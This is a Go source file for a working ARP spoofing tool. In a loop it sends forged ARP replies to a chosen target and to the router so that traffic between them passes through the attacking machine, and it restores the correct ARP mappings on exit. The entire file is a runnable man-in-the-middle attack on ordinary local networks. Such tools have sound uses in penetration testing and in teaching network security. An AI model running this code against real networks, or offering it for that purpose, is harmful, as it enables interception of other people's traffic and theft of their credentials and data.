package main

import (
	"context"
	"fmt"
	"net"
	"os/signal"
	"syscall"
	"time"

	"github.com/VitaliyJ/goarp"

	"github.com/fatih/color"
	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
	"github.com/google/gopacket/pcap"
)

const defaultInterfaceName = "eth0"

var targetMAC net.HardwareAddr
var routerMAC net.HardwareAddr

var termColorGray = color.RGB(125, 125, 125)

func main() {
	cfg := goarp.ReadConfig()

	arpTable, err := goarp.ReadARPTable(cfg.InterfaceName())
	if err != nil {
		color.Red("Error reading ARP table: %s\n", err.Error())
		return
	}

	// save actual target & router MAC addresses
	for _, arpRecord := range arpTable {
		if arpRecord.IP == cfg.Target() {
			parsed, err := net.ParseMAC(arpRecord.MAC)
			if err != nil {
				color.Red("Error parsing target MAC address %s: %s\n", arpRecord.MAC, err.Error())
				return
			}
			targetMAC = parsed
		}
		if arpRecord.IP == cfg.Host() {
			parsed, err := net.ParseMAC(arpRecord.MAC)
			if err != nil {
				color.Red("Error parsing router MAC address %s: %s\n", arpRecord.MAC, err.Error())
				return
			}
			routerMAC = parsed
		}
	}

	if targetMAC.String() == "" || routerMAC.String() == "" {
		color.Red(
			"the target MAC address or router MAC address was not found in ARP table. Target MAC: '%s', Router MAC: '%s'\n",
			targetMAC.String(),
			routerMAC.String(),
		)
		return
	}

	// get MAC address of our machine
	iface, err := net.InterfaceByName(cfg.InterfaceName())
	if err != nil {
		if cfg.InterfaceName() == defaultInterfaceName {
			color.Red("can not get interface %s, %s - consider using -i to set interface name", cfg.InterfaceName(), err)
		} else {
			color.Red("can not get interface %s, %s", cfg.InterfaceName(), err)
		}
		return
	}

	// start listening os signals
	ctx, stop := signal.NotifyContext(context.Background(), syscall.SIGINT, syscall.SIGTERM)
	defer stop()

	// open the device for capturing
	handle, err := pcap.OpenLive(cfg.InterfaceName(), cfg.SnapshotLen(), true, cfg.ErrTimeout())
	if err != nil {
		color.Red("Failed to open pcap interface: %s\n", err.Error())
		return
	}
	defer handle.Close()

	color.Green("Starting")

	targetIP := net.ParseIP(cfg.Target())
	routerIP := net.ParseIP(cfg.Host())

	for {
		if err := ctx.Err(); err != nil {
			color.Red("Cancelled")
			break
		}

		// send ARP request to router with our MAC and target IP
		if err := sendARPRequest(handle, iface.HardwareAddr, routerMAC, targetIP, routerIP); err != nil {
			color.Red("Failed: sending request to router: %s\n", err.Error())
			break
		}

		// send ARP request to target with our MAC and router IP
		if err := sendARPRequest(handle, iface.HardwareAddr, targetMAC, routerIP, targetIP); err != nil {
			color.Red("Failed: sending request to target: %s\n", err.Error())
			break
		}

		// send requests each 2 seconds
		time.Sleep(2 * time.Second)
	}

	if _, err := termColorGray.Println("Stopping"); err != nil {
		color.Red("Failed to print info to terminal: %s\n", err.Error())
	}

	stopSpoofing(handle, targetIP, routerIP)
	color.Green("Done")
}

func sendARPRequest(
	handle *pcap.Handle,
	sourceMAC, destinationMAC, sourceIP, destinationIP []byte,
) error {
	// Set up all the layers' fields we can.
	eth := layers.Ethernet{
		SrcMAC:       sourceMAC,
		DstMAC:       destinationMAC,
		EthernetType: layers.EthernetTypeARP,
	}
	arp := layers.ARP{
		AddrType:          layers.LinkTypeEthernet,
		Protocol:          layers.EthernetTypeIPv4,
		HwAddressSize:     6,
		ProtAddressSize:   4,
		Operation:         layers.ARPReply,
		SourceHwAddress:   sourceMAC,
		SourceProtAddress: sourceIP,
		DstHwAddress:      destinationMAC,
		DstProtAddress:    destinationIP,
	}
	// Set up buffer and options for serialization.
	buf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{
		FixLengths:       true,
		ComputeChecksums: true,
	}

	if err := gopacket.SerializeLayers(buf, opts, &eth, &arp); err != nil {
		return fmt.Errorf("serializing ARP packet error: %w", err)
	}
	if err := handle.WritePacketData(buf.Bytes()); err != nil {
		return fmt.Errorf("writing ARP packet error: %w", err)
	}


	_, _ = termColorGray.Printf(
		"arp request sent, source MAC: %s, destination MAC: %s, sourse IP: %s, destination IP: %s\n",
		net.HardwareAddr(sourceMAC).String(),
		net.HardwareAddr(destinationMAC).String(),
		net.IP(sourceIP).String(),
		net.IP(destinationIP).String(),
	)

	return nil
}

func stopSpoofing(handle *pcap.Handle, targetIP, routerIP []byte) {
	for i := 0; i < 5; i++ {
		// send several requests to router with target's IP and MAC addresses
		if err := sendARPRequest(handle, targetMAC, routerMAC, targetIP, routerIP); err != nil {
			color.Red("Stopping failed: %s\n", err.Error())
			return
		}

		// send several requests to target with router's IP and MAC addresses
		if err := sendARPRequest(handle, routerMAC, targetMAC, routerIP, targetIP); err != nil {
			color.Red("Stopping failed: %s\n", err.Error())
			return
		}

		time.Sleep(500 * time.Millisecond)
	}
}
